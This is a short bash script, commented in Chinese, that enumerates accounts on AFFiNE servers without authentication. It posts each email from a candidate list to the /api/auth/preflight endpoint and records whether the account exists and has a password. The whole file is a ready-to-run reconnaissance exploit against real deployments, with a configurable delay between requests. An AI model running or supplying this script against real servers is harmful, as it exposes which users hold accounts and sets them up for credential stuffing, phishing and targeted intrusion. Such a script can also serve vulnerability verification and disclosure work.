#!/usr/bin/env bash
# AFFiNE /api/auth/preflight 未鉴权账号枚举
# 用法: bash affine_preflight_enum.sh https://affine.<域> candidates.txt [间隔秒,默认1.0]
set -u
BASE="${1:?usage: $0 https://affine.example.com candidates.txt [delay]}"
LIST="${2:?missing candidates.txt}"
DELAY="${3:-1.0}"

while IFS= read -r email; do
  [ -z "$email" ] && continue
  case "$email" in \#*) continue;; esac
  resp=$(curl --noproxy '*' -sS -m 15 -X POST "$BASE/api/auth/preflight" \
      -H 'Content-Type: application/json' \
      --data "{\"email\":\"$email\"}" \
      -w '\n%{http_code}' 2>/dev/null)
  code=$(printf '%s' "$resp" | tail -n1)
  body=$(printf '%s' "$resp" | sed '$d')
  reg=$(printf '%s' "$body" | grep -o '"registered"[[:space:]]*:[[:space:]]*[a-z]*' | grep -o '[a-z]*$')
  hp=$(printf '%s' "$body" | grep -o '"hasPassword"[[:space:]]*:[[:space:]]*[a-z]*' | grep -o '[a-z]*$')
  printf '%s\t%s\t%s\t%s\n' "$email" "${reg:-?}" "${hp:-?}" "$code"
  sleep "$DELAY"
done < "$LIST"
